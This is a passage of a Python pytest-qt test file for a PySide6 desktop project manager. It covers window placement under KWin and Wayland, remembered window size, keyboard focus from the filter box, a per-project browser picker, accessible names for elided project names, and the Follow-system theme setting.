    a working KWin session. Not asked is asked again, once, a little later."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 10)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []

    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    assert window._centre_action.isEnabled(), "Centre was disabled unasked"
    qtbot.waitUntil(lambda: len(asked) == 2, timeout=2000)

    assert asked[1] == placement.DBUS_TIMEOUT_S
    qtbot.waitUntil(lambda: bool(calls), timeout=2000)
    assert (calls[0].x, calls[0].y) == (100, 200)
    assert window._centre_action.isEnabled()


def test_a_late_kwin_yes_does_not_move_a_window_the_user_moved(
    qtbot, built, monkeypatch
) -> None:
    """The retry restores the remembered position only for a window nobody has
    moved since the first placement tick. A user who dragged the window in the
    meantime keeps where they put it."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 300)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    qtbot.wait(20)  # the first placement tick has run, and skipped: unasked
    window.move(321, 123)

    qtbot.waitUntil(lambda: len(asked) == 2, timeout=3000)
    qtbot.wait(20)

    assert calls == []
    assert window._centre_action.isEnabled()


def test_a_late_kwin_yes_does_not_move_a_window_the_user_has_used(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1616 (review row 15.4). The guard above relied on `moveEvent`,
    and the retry only runs on Wayland, where a program is not told its own
    position, so a drag likely gave no event and the window was pulled back.
    Any click or key press after the placement tick now counts: a skipped
    restore leaves the window where the compositor put it.

    Dies on restoring after the user pressed in the window."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 300)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    qtbot.wait(20)
    from PySide6.QtTest import QTest

    QTest.mouseClick(window.windowHandle(), Qt.MouseButton.LeftButton)

    qtbot.waitUntil(lambda: len(asked) == 2, timeout=3000)
    qtbot.wait(20)

    assert calls == []


def test_a_remembered_size_is_bounded_by_the_screen_it_will_be_placed_on(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1616 (review row 15.3). The size was bounded by the screen the
    window first appeared on, normally the primary: a 3000x1800 window saved
    on a 4K second monitor came back laptop-sized, was placed there at that
    size, and was saved smaller for good. ADR-0007 says the CURRENT screens.

    Dies on bounding by the window's first screen."""

    class Big:
        def availableGeometry(self) -> QRect:
            return QRect(1920, 0, 3840, 2160)

    window = geometry_window(qtbot, built, two_rows(), position=(2000, 100))
    window._can_place = True
    window._placement_tick_done = False
    monkeypatch.setattr(
        mainwindow.QApplication,
        "screenAt",
        staticmethod(lambda point: Big() if point.x() >= 1920 else None),
    )

    assert window._bounded_to_screen(QSize(3000, 1800)) == QSize(3000, 1800)
    small = window.screen().availableGeometry()
    window._placement_tick_done = True
    assert window._bounded_to_screen(QSize(3000, 1800)) == small.size(), (
        "once placed, the screen it is on bounds it: the user may have moved it"
    )
    window._placement_tick_done = False
    window._can_place = False
    assert window._bounded_to_screen(QSize(3000, 1800)) == QSize(3000, 1800).boundedTo(
        small.size()
    ), "a window that cannot be placed stays where it is, so its own screen bounds it"


def test_a_late_kwin_yes_does_not_place_a_window_never_shown(
    qtbot, built, monkeypatch
) -> None:
    """Started in the tray, the window has not been shown when the retry
    runs; KWin would be asked to move a window it does not have. The first
    show places it instead (LWSM-1595, review row 15.6)."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 10)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    controller = build_controller(built, two_rows(), FakeProbe(5005))
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target) or target,
    )
    qtbot.addWidget(window)
    window.start_in_tray()

    qtbot.waitUntil(lambda: len(asked) == 2, timeout=2000)
    qtbot.wait(20)
    assert calls == [], "a window never shown was placed"
    assert window._centre_action.isEnabled()

    with qtbot.waitExposed(window):
        window.show()
    qtbot.waitUntil(lambda: bool(calls), timeout=2000)
    assert (calls[0].x, calls[0].y) == (100, 200)


def test_centre_asks_an_unasked_kwin_before_it_moves_anything(
    qtbot, built, monkeypatch
) -> None:
    """The user may reach Centre before the retry runs. It asks then, with
    the full timeout: the wait is one the user started."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 60_000)
    asked = unasked_kwin(monkeypatch, later=True)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda target, **kw: calls.append(kw) or target,
    )

    window._centre_action.trigger()

    assert asked[1:] == [placement.DBUS_TIMEOUT_S]
    assert calls and calls[-1].get("centre") is True


def test_a_retry_that_finds_no_kwin_disables_centre(qtbot, built, monkeypatch) -> None:
    """Asked properly and answered no: ADR-0007's case, disabled with its
    reason, and nothing is placed."""
    monkeypatch.setattr(mainwindow, "KWIN_RETRY_MS", 10)
    asked = unasked_kwin(monkeypatch, later=False)
    calls: list[object] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        place=lambda target, **_kw: calls.append(target),
    )
    qtbot.waitUntil(lambda: len(asked) == 2, timeout=2000)
    qtbot.wait(20)

    assert not window._centre_action.isEnabled()
    assert calls == []


def test_centre_on_screen_carries_a_mnemonic_and_is_retranslated(qtbot, built) -> None:
    """`§ O8` clause 2 — every action reachable from the keyboard — and the
    label set in `_retranslate_menus` rather than at construction, so
    LanguageChange has one place to go."""
    window = geometry_window(qtbot, built, two_rows())

    assert window._centre_action.text() == "&Centre on screen"
    window._centre_action.setText("")
    window._view_menu.setTitle("")
    window.changeEvent(QEvent(QEvent.Type.LanguageChange))

    assert window._centre_action.text() == "&Centre on screen"
    assert window._view_menu.title() == "&View"


def test_an_enabled_centre_action_explains_nothing_extra(qtbot, built) -> None:
    """The whole point of the disabled one is that it explains itself, so the
    enabled one must not also carry an explanation.

    Asserted as "the tooltip is the label" and not as "there is no tooltip",
    because there is no such state: `setToolTip("")` leaves a `QAction`
    falling back to its own text, the same way `setAccessibleName("")` leaves
    a widget in the accessibility tree. Writing the assertion the other way
    round would fail against correct code.
    """
    window = geometry_window(qtbot, built, two_rows())

    assert window._centre_action.isEnabled()
    assert window._centre_action.toolTip() == "Centre on screen"


def test_centre_reports_when_the_desktop_refuses(qtbot, built) -> None:
    """`place_window` returning `None` is what the user is told about, rather
    than an action that appears to have worked."""
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda *_args, **_kwargs: None,
    )

    window.centre_on_screen()

    assert "would not let the window be moved" in message_of(window)


def test_placement_is_told_the_frame_margins(qtbot, built, monkeypatch) -> None:
    """LWSM-1354. On X11 the frame is what must fit the work area, and only the
    window knows how big its decoration came out. The offscreen platform draws
    none, so the frame is widened here to stand in for a window manager's."""
    calls: list[dict] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        place=lambda *_args, **kwargs: calls.append(kwargs) or None,
    )
    real = window.frameGeometry()
    monkeypatch.setattr(
        window,
        "frameGeometry",
        lambda: QRect(real.x(), real.y(), window.width() + 2, window.height() + 27),
    )

    window.centre_on_screen()

    assert calls[-1]["frame_margins"] == (2, 27)


def test_rows_arriving_after_the_restore_do_not_undo_the_remembered_size(
    qtbot, built, big_screen
) -> None:
    """The ordering in which `_apply_default_geometry` runs LAST, which is the
    only one where its preference for the remembered size decides anything.

    `_sync_rows` runs inside `__init__`, so a window built with records already
    knows about them and sizes itself before it is ever shown — and
    `_restore_size_and_state`, which fires off the first `showEvent`, then has the
    last word whatever `_apply_default_geometry` decided. Built with NOTHING,
    the order reverses: the restore happens first and the measured size lands
    afterwards, on top of the size the user chose.

    Found by a mutation that survived the whole suite on 2026-08-21 — every
    other test here reaches this method through the ordering in which its
    result is immediately overwritten, so the branch ran and could not be
    observed. A first run with an empty or unreadable `projects.json` is the
    live case, and a rescan that finds the user's first project is the other.
    """
    controller = build_controller(built, [], FakeProbe(5005))
    window = MainWindow(
        controller, Theme.default(), [], position=(0, 0), size=(905, 505)
    )
    qtbot.addWidget(window)
    with qtbot.waitExposed(window):
        window.show()
    qtbot.wait(1)
    assert rows_of(window) == [], "the restore must happen before any row exists"

    controller.set_records(two_rows())
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(1)

    assert len(rows_of(window)) == 2, "the rows must arrive AFTER the restore"
    assert (window.width(), window.height()) == (905, 505)


def test_rows_arriving_after_the_restore_still_bound_an_oversized_size(
    qtbot, built
) -> None:
    """The same reversed ordering, with a size no screen can hold.

    The test above pins that `_apply_default_geometry` prefers the remembered
    size when it runs last; this pins that preferring it is not the same as
    applying it whole. Dropping the bound there survived the whole suite on
    2026-08-25 — every other oversized test reaches the method through the
    ordering in which its result is overwritten by the restore, so the bound
    ran and could not be observed. Same shape as the mutation that produced the
    test above, one property along.
    """
    room = QApplication.primaryScreen().availableGeometry()
    controller = build_controller(built, [], FakeProbe(5005))
    window = MainWindow(
        controller, Theme.default(), [], position=(0, 0), size=oversized()
    )
    qtbot.addWidget(window)
    with qtbot.waitExposed(window):
        window.show()
    qtbot.wait(1)

    controller.set_records(two_rows())
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(1)

    assert len(rows_of(window)) == 2, "the rows must arrive AFTER the restore"
    assert window.width() <= room.width()
    assert window.height() <= room.height()


def test_a_wayland_session_stores_the_size_and_leaves_the_position_alone(
    qtbot, built, monkeypatch, big_screen
) -> None:
    """The finding that shaped the whole item, asserted at the seam.

    Under Wayland a client is never told where it is, so Qt answers 0,0 —
    which is a real position, not an error, and would be written as though the
    user had put the window in the corner. Measured against real KWin on
    2026-08-21: the compositor reported this app's window at 640,480 while Qt
    reported 0,0, and 0,0 is what reached `settings.json`.

    Asserted as the FLAG rather than as the absence of coordinates, because
    the window cannot know what is already stored — leaving the existing
    position untouched is `build_window`'s half, and it has its own test. The
    size is stored either way: it is the half Wayland can answer.
    """
    monkeypatch.setenv("XDG_SESSION_TYPE", "wayland")
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.resize(960, 470)
    qtbot.wait(1)

    window.close()

    ((rect, _maximized, position_known),) = stored
    assert not position_known, "a Wayland session cannot know where it is"
    assert rect is not None
    assert (rect.width, rect.height) == (960, 470), "the size is still knowable"


def test_a_position_in_the_file_is_still_restored_under_wayland(
    qtbot, built, big_screen
) -> None:
    """Placement and reading are different problems, and only one of them is
    refused.

    So a position recorded under X11, or typed into the hand-editable file, is
    honoured on a Wayland session even though that session could never have
    written it. Losing that would make the stored coordinates useless to the
    very users ADR-0007's KWin path was built for.
    """
    asked: list[Rect] = []
    geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(100, 200),
        size=(REMEMBERED_WIDTH, 480),
        place=wayland_place(asked),
    )

    assert [(rect.x, rect.y) for rect in asked] == [(100, 200)]


def test_a_window_already_exposed_restores_without_waiting_for_an_expose(
    qtbot, built, big_screen
) -> None:
    """The fallback branch in `showEvent`, which no ordinary show reaches.

    A window is not exposed while its own `showEvent` is still running, so the
    event filter is what fires in practice. The branch exists because a
    platform that had already presented the surface would otherwise wait for
    an Expose that is never coming again — and the symptom would be a position
    that is silently never restored, which is the whole failure mode ADR-0007
    is about.

    Driven by re-arming the guard on a window that IS exposed, because there
    is no way to ask Qt to deliver the events in the other order. Found by a
    mutation that survived the suite on 2026-08-21.
    """
    asked: list[Rect] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        position=(60, 70),
        size=(REMEMBERED_WIDTH, 480),
        place=wayland_place(asked),
    )
    assert window.windowHandle().isExposed(), "the fixture must leave it exposed"
    asked.clear()

    window._geometry_restored = False
    window.showEvent(QShowEvent())
    qtbot.wait(1)

    assert [(rect.x, rect.y) for rect in asked] == [(60, 70)]


# --- LWSM-1156: Enter in the filter box jumps to the first remaining row ------
#
# `keyboard_window` and `shown_names` are LWSM-1040's, reused rather than
# rebuilt: three rows wherever a test counts them, and `show=True` only where
# `hasFocus` is asserted, which needs an ACTIVE window. The digit-into-the-box
# case already has a test up there — this item adds a second reason for the
# window and the filter to disagree about a key, not a second copy of it.


def test_enter_in_the_filter_box_focuses_the_first_remaining_row(qtbot, built) -> None:
    """The keystroke the item exists to save (LWSM-1156).

    After `/` and typing, the caret is in the filter box and reaching the
    narrowed list needed a Tab. The app was fully keyboard-operable without
    this — a keystroke saved, not a gap closed, which is why it was out of
    LWSM-1040's filed scope.

    Filtered to the SECOND of three, so a handler that focuses row zero of the
    unfiltered list rather than the first row still showing fails here. That
    distinction is the whole behaviour, and against an unfiltered list the two
    are the same widget.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"], show=True)
    window._filter.setFocus()
    qtbot.waitUntil(window._filter.hasFocus, timeout=2000)

    qtbot.keyClicks(window._filter, "bet")
    qtbot.keyClick(window._filter, Qt.Key.Key_Return)

    assert shown_names(window) == ["beta"], "the filter must have narrowed first"
    focused = [row for row in window._ordered_rows() if row.hasFocus()]
    assert [row._name.text() for row in focused] == ["beta"]


def test_enter_on_a_filter_matching_nothing_does_not_move_focus(qtbot, built) -> None:
    """The edge case the bullet names by name: an empty result set.

    Enter with no remaining rows does nothing and must not move focus or
    raise. Somewhere arbitrary would be worse than leaving the caret where the
    user is typing — a filter matching nothing is the normal state halfway
    through a word.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"], show=True)
    window._filter.setFocus()
    qtbot.waitUntil(window._filter.hasFocus, timeout=2000)

    qtbot.keyClicks(window._filter, "no-such-project")
    qtbot.keyClick(window._filter, Qt.Key.Key_Return)

    assert shown_names(window) == []
    assert window._filter.hasFocus(), "the caret must stay where the user is typing"


def test_enter_on_a_row_still_clicks_that_row_button(qtbot, built) -> None:
    """The meaning LWSM-1156 must NOT change.

    Two Enters now live in one window: this one clicks the focused row's
    enabled button (LWSM-1040), and the filter box's jumps to the first match.
    Qt's propagation separates them — a `QLineEdit` consumes Return and emits
    `returnPressed`, so the key never reaches a row — and neither handler names
    the other. This is what fails if someone ever "fixes" that with a guard.
    """
    window, controller = keyboard_window(
        qtbot, built, ["alpha", "beta", "gamma"], show=True
    )
    row = window._ordered_rows()[1]
    row.setFocus()
    qtbot.waitUntil(row.hasFocus, timeout=2000)
    started: list[str] = []
    controller.start_project = lambda path: started.append(path.name)

    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert started == ["beta"], "Enter on a row must still drive that row's button"


# --- LWSM-1187: a browser per project -----------------------------------------

BROWSERS = (
    Browser("firefox.desktop", "Firefox", ("/bin/firefox", "%u")),
    Browser("brave.desktop", "Brave", ("/bin/brave", "%u")),
)


def browser_window(qtbot, built, tmp_path, records, saves=None):
    """A writable window whose installed-browser list is injected, not scanned."""
    return rescan_window(
        qtbot,
        built,
        records,
        tmp_path,
        FakeScanResult(projects=()),
        saves=saves,
        browsers_available=BROWSERS,
    )


def with_browser(name: str, port: int | None, entry_id: str | None):
    return dataclasses.replace(record(name, port), browser=entry_id)


def test_the_picker_offers_the_default_and_every_installed_browser(
    qtbot, built, tmp_path
) -> None:
    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    box = row_named(window, "a").browser_box

    assert [box.itemText(i) for i in range(box.count())] == [
        "Auto",
        "Firefox",
        "Brave",
    ]
    assert box.currentIndex() == 0, "no stored choice must read as the default"


def _picker_items_reporting_focus(box) -> list[str]:
    """The picker's list items whose accessible state says FOCUSED."""
    from PySide6.QtGui import QAccessible

    picker = QAccessible.queryAccessibleInterface(box)
    focused = []
    for i in range(picker.childCount()):
        child = picker.child(i)
        for j in range(child.childCount()):
            item = child.child(j)
            if item.state().focused:
                focused.append(item.text(QAccessible.Text.Name))
    return focused


def test_a_closed_picker_reports_no_item_as_focused(qtbot, built, tmp_path) -> None:
    """LWSM-1504. Qt marks the popup list's CURRENT item focused whether or
    not the list has focus, so every row's closed picker told the
    accessibility bus that "Auto" had the focus (measured on a private AT-SPI
    bus, 2026-11-05). After a choice too, since a choice moves the current
    item; and an opened popup still marks the chosen item, so keyboard
    navigation in it starts there."""
    window, _ = browser_window(
        qtbot, built, tmp_path, [record("a", 3000), record("b", 3001)]
    )
    boxes = [row_named(window, name).browser_box for name in ("a", "b")]
    assert all(_picker_items_reporting_focus(box) == [] for box in boxes)

    box = boxes[0]
    box.setCurrentIndex(2)
    assert _picker_items_reporting_focus(box) == []

    box.showPopup()
    try:
        assert box.view().currentIndex().row() == 2, "the open list lost its place"
        # A refresh moving the choice while the list is open moves its
        # highlight; clearing it there would strand the keyboard.
        box.setCurrentIndex(1)
        assert box.view().currentIndex().row() == 1
        box.setCurrentIndex(2)
    finally:
        box.hidePopup()
    # Not at once: Qt reads the list's current item AFTER it closes the list,
    # to learn what was picked, so the clearing waits a turn (LWSM-1549).
    qtbot.waitUntil(lambda: _picker_items_reporting_focus(box) == [])
    assert box.currentText() == "Brave"


@pytest.mark.parametrize("how", ["keyboard", "mouse"])
def test_picking_from_the_open_list_keeps_the_choice(
    qtbot, built, tmp_path, how
) -> None:
    """LWSM-1549. Qt closes the list and only then reads its current item to
    learn what was picked. The picker cleared that item as the list closed
    (LWSM-1504), so every pick read as "nothing": the box went blank and the
    project's saved browser was wiped. Reported on 0.5.1; the LWSM-1504 test
    opened and closed the list and never picked from it."""
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "brave.desktop")]
    )
    box = row_named(window, "a").browser_box
    assert box.currentText() == "Brave"

    box.showPopup()
    view = box.view()
    if how == "keyboard":
        qtbot.keyClick(view, Qt.Key.Key_Up)
        qtbot.keyClick(view, Qt.Key.Key_Return)
    else:
        spot = view.visualRect(box.model().index(1, 0)).center()
        qtbot.mouseMove(view.viewport(), spot)
        qtbot.mouseClick(view.viewport(), Qt.MouseButton.LeftButton, pos=spot)

    assert box.currentText() == "Firefox"
    assert controller.records()[0].browser == "firefox.desktop"
    qtbot.waitUntil(lambda: _picker_items_reporting_focus(box) == [])


def test_the_picker_shows_the_stored_choice(qtbot, built, tmp_path) -> None:
    window, _ = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "brave.desktop")]
    )
    assert row_named(window, "a").browser_box.currentText() == "Brave"


def test_a_browser_that_is_no_longer_installed_reads_as_the_default(
    qtbot, built, tmp_path
) -> None:
    """Uninstalling a browser must not lose the choice, or break the row.

    The picker falls back to the default entry rather than growing a phantom
    row for something that cannot be launched — and the stored id STAYS in the
    file, so reinstalling the browser restores the choice. Asserting the record
    is the half that would otherwise rot: a fallback that also cleared the field
    would look identical here.
    """
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "uninstalled.desktop")]
    )
    assert row_named(window, "a").browser_box.currentIndex() == 0
    assert controller.records()[0].browser == "uninstalled.desktop"


def test_opening_with_an_uninstalled_browser_says_so(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1055's third acceptance criterion, which LWSM-1187 first missed.

    "a browser since uninstalled falls back to the default with a visible
    message rather than failing silently". The picker already reads "Auto"
    in this state, and that is NOT the message: it is indistinguishable
    from a project nobody ever chose one for.
    """
    opened: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "uninstalled.desktop")]
    )
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    assert opened == ["http://localhost:3000/"], "it must still open"
    assert "not installed" in message_of(window)


def test_opening_with_no_browser_chosen_says_nothing(qtbot, built, tmp_path) -> None:
    """The other half, and the one that keeps the message meaningful.

    A project that never had a choice is the common case. Announcing the
    fallback there would put a notice under every ordinary Open, and a message
    everybody learns to ignore is worth nothing when it is true.
    """
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    window._open_url = lambda url: True

    window._open_project(controller.records()[0].path)

    assert "not installed" not in message_of(window)


def test_choosing_a_browser_writes_it_to_the_registry(qtbot, built, tmp_path) -> None:
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000)], saves
    )
    box = row_named(window, "a").browser_box
    box.setCurrentIndex(box.findData("firefox.desktop"))

    assert [r.browser for _path, records, _load in saves for r in records] == [
        "firefox.desktop"
    ]
    assert controller.records()[0].browser == "firefox.desktop"


def test_choosing_the_default_again_stores_none_rather_than_an_empty_string(
    qtbot, built, tmp_path
) -> None:
    """One spelling of "no preference" in the file, so `by_id` has one case."""
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "firefox.desktop")], saves
    )
    row_named(window, "a").browser_box.setCurrentIndex(0)

    assert controller.records()[0].browser is None


def test_rendering_a_changed_choice_does_not_write_it_back(
    qtbot, built, tmp_path
) -> None:
    """The `QSignalBlocker` in `update_from`, which is easy to leave out.

    The view's browser MUST change here. A first draft re-rendered a row whose
    stored choice already matched the box, and the mutation run showed it was
    vacuous: `setCurrentIndex` emits nothing when the index does not move, so
    deleting the blocker left it green. The live case is a rescan or a profile
    import arriving with a different browser — `update_from` then moves the
    index, and without the blocker that fires `currentIndexChanged`, whose
    handler writes projects.json. Rendering must never write.
    """
    saves: list = []
    window, controller = browser_window(
        qtbot, built, tmp_path, [record("a", 3000)], saves
    )
    row = row_named(window, "a")
    assert row.browser_box.currentIndex() == 0, "precondition: no choice yet"
    saves.clear()

    row.update_from(
        dataclasses.replace(controller.rows()[0], browser="firefox.desktop")
    )

    assert row.browser_box.currentText() == "Firefox", "precondition: it moved"
    assert saves == [], f"{len(saves)} registry writes from rendering alone"


def test_open_launches_the_chosen_browser_and_not_the_desktop_default(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Driven through `_open_project` rather than the button.

    The button's wiring is pinned by the existing Open tests; what is new here
    is which of the two routes `_open_project` takes, and enabling the button
    needs a bound port and a supervised child this fixture has no reason to
    build.
    """
    launched: list = []
    fell_back: list = []
    monkeypatch.setattr(
        mainwindow.browsers,
        "open_url",
        lambda browser, url: launched.append((browser.entry_id, url)),
    )
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "brave.desktop")]
    )
    window._open_url = lambda url: fell_back.append(url) or True

    window._open_project(controller.records()[0].path)

    assert launched == [("brave.desktop", "http://localhost:3000/")]
    assert fell_back == [], "the desktop default must not also be consulted"


def test_open_falls_back_to_the_desktop_default_when_nothing_is_chosen(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    launched: list = []
    opened: list = []
    monkeypatch.setattr(
        mainwindow.browsers, "open_url", lambda b, u: launched.append(u)
    )
    window, controller = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    assert opened == ["http://localhost:3000/"]
    assert launched == []


def test_a_browser_that_fails_to_launch_is_reported_not_silent(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Silence here looks exactly like a browser that opened behind the window."""

    def boom(browser, url):
        raise mainwindow.browsers.BrowserError("no such binary")

    monkeypatch.setattr(mainwindow.browsers, "open_url", boom)
    window, controller = browser_window(
        qtbot, built, tmp_path, [with_browser("a", 3000, "firefox.desktop")]
    )

    window._open_project(controller.records()[0].path)

    assert "Could not open a browser" in message_of(window)


# --- LWSM-1174: the name column is capped so the row stays in the lens ---------


def test_a_long_project_name_is_elided_and_keeps_its_full_name(qtbot, built) -> None:
    long_name = "customer-dashboard-frontend-v2"
    window, _ = window_for(qtbot, built, [record(long_name, 5005)], FakeProbe(5005))
    row = rows_of(window)[0]

    assert row._name.text() != long_name, "an uncapped name blows the lens budget"
    assert row._name.text().endswith("…")
    assert long_name.startswith(row._name.text().rstrip("…"))
    assert tooltip_text(row._name.toolTip()) == long_name, (
        "the whole name must stay reachable"
    )
    assert (
        row.accessibleName() == f"running, port 5005 (confirmed), named {long_name}"
    ), (
        "a screen reader is read the FULL name — elision is a fitting concern, "
        "and an announcement of a truncated name helps nobody"
    )


def test_every_control_in_the_row_is_named_with_the_FULL_project_name(
    qtbot, built, tmp_path
) -> None:
    """Elision is a fitting concern and must not reach the accessibility tree.

    Found by running the app rather than by a test: every one of these read
    `self._name.text()`, which since LWSM-1174 is the ELIDED string, so a screen
    reader got "Start customer-dash…" — four identical-sounding controls whose
    whole purpose (`§ O8`) is telling one project's buttons from another's. The
    existing tree test could not see it: its fixture's name is short enough that
    elided and full are the same string.
    """
    long_name = "customer-dashboard-frontend-v2"
    window, _ = browser_window(qtbot, built, tmp_path, [record(long_name, 5005)])
    row = rows_of(window)[0]
    # The picker's description as ANNOUNCED, not the property: a combo box
    # ignores its accessible-name property, which is how "Browser for" once
    # never reached a screen reader while a property check stayed green.
    from PySide6.QtGui import QAccessible

    picker = QAccessible.queryAccessibleInterface(row.browser_box)

    assert row._name.text() != long_name, "precondition: the label IS elided"
    assert [
        row.start_button.accessibleName(),
        row.stop_button.accessibleName(),
        row.restart_button.accessibleName(),
        row.open_button.accessibleName(),
        picker.text(QAccessible.Text.Description),
    ] == [
        f"Start {long_name}",
        f"Stop {long_name}",
        f"Restart {long_name}",
        f"Open {long_name} in a browser",
        f"Browser for {long_name}",
    ]


def test_a_short_project_name_is_untouched_and_carries_no_tooltip(qtbot, built) -> None:
    """A tooltip repeating the visible text is noise a magnifier user dismisses.

    This is also the guard on the boundary: `elidedText` is free to cut a string
    whose advance merely EQUALS the width it is handed, and the column is set to
    exactly that advance for every name under the cap. Without the explicit
    fits-check, "alpha" rendered as "alp…".
    """
    window, _ = window_for(qtbot, built, [record("alpha", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]

    assert row._name.text() == "alpha"
    assert row._name.toolTip() == ""


def test_the_row_still_fits_one_lens_view_with_a_browser_picker(
    qtbot, built, tmp_path
) -> None:
    """The band, with the longest name and the picker together (LWSM-1187).

    Measured 2026-08-24: this row was 593 px before the picker existed — 7 px
    inside the limit — and 677 px with an uncapped name column and the picker.
    Capping the name is what bought it back. Both halves are asserted in ONE
    test on purpose: either alone passes against a row that is wrong.
    """
    window, _ = browser_window(
        qtbot, built, tmp_path, [record("customer-dashboard-frontend-v2", 5005)]
    )
    with qtbot.waitExposed(window):
        window.show()
    window.resize(1400, window.height())
    qtbot.waitUntil(lambda: window.width() == 1400, timeout=2000)
    row = rows_of(window)[0]

    assert row.browser_box.isVisible(), "the picker must actually be in the row"
    right_edge = lens_edge(row)
    assert right_edge <= READABLE_BAND_PX, (
        f"the row's controls end at x={right_edge}, outside the "
        f"{READABLE_BAND_PX} px lens the user has to read it through"
    )


def test_the_widest_port_wording_still_fits_one_lens_view(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1393: the band against the widest port cell there is — a five-digit
    port, "(sources differ)", the long name and the picker together. One line,
    that cell put the controls near 665 px in the suite's font; the confidence
    word on its own line is what brings it back. The cell text is asserted too,
    so a fixture that stopped producing that wording cannot pass by accident."""
    window, _ = browser_window(
        qtbot,
        built,
        tmp_path,
        [
            dataclasses.replace(
                record("customer-dashboard-frontend-v2", 65535),
                port_conflicts=CONFLICT,
            )
        ],
    )
    with qtbot.waitExposed(window):
        window.show()
    window.resize(1400, window.height())
    qtbot.waitUntil(lambda: window.width() == 1400, timeout=2000)
    row = rows_of(window)[0]

    assert row._port.text() == "port 65535\n(sources differ)"
    assert row.browser_box.isVisible(), "the picker must actually be in the row"
    right_edge = lens_edge(row)
    assert right_edge <= READABLE_BAND_PX, (
        f"the row's controls end at x={right_edge}, outside the "
        f"{READABLE_BAND_PX} px lens the user has to read it through"
    )


def test_the_widest_starting_wording_still_fits_one_lens_view(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1403 INV-8: the band against the widest state cell there is — a
    start at 3599 s of about 3600 s, grouped as en_US groups it — beside the
    widest port cell, the long name and the picker. The cell text is asserted
    too, so a fixture that stopped producing that wording cannot pass."""
    from PySide6.QtCore import QLocale

    before = QLocale()
    QLocale.setDefault(QLocale(QLocale.Language.English, QLocale.Country.UnitedStates))
    try:
        window, controller = browser_window(
            qtbot,
            built,
            tmp_path,
            [
                dataclasses.replace(
                    record("customer-dashboard-frontend-v2", 65535),
                    port_conflicts=CONFLICT,
                )
            ],
        )
        with qtbot.waitExposed(window):
            window.show()
        window.resize(1400, window.height())
        qtbot.waitUntil(lambda: window.width() == 1400, timeout=2000)
        row = rows_of(window)[0]
        row.update_from(
            dataclasses.replace(
                controller.rows()[0],
                status=ProjectStatus.STARTING,
                starting_for=3599.0,
                usual_start_seconds=3600,
            )
        )
        QApplication.processEvents()

        assert row._state.text() == "starting (3,599s of about 3,600s)"
        assert row.browser_box.isVisible(), "the picker must actually be in the row"
        right_edge = lens_edge(row)
        assert right_edge <= READABLE_BAND_PX, (
            f"the row's controls end at x={right_edge}, outside the "
            f"{READABLE_BAND_PX} px lens the user has to read it through"
        )
    finally:
        QLocale.setDefault(before)


# --- LWSM-1244: Follow system -------------------------------------------------


def test_follow_system_saves_the_rule_and_not_the_palette_it_resolved_to(
    qtbot, built
) -> None:
    """The whole point of the feature, and the one way to lose it silently.

    Saving `ledger` here would look right on screen and be a different setting:
    the next launch would open light on a desktop that had since gone dark,
    and the user would have no way to tell the rule had been converted into a
    fixed choice behind them."""
    saved: list[str] = []
    window = themed_window(qtbot, built, saved.append, dark=False)

    window._theme_actions[FOLLOW_SYSTEM].trigger()

    assert saved == [FOLLOW_SYSTEM]
    assert window._theme is THEMES["ledger"]


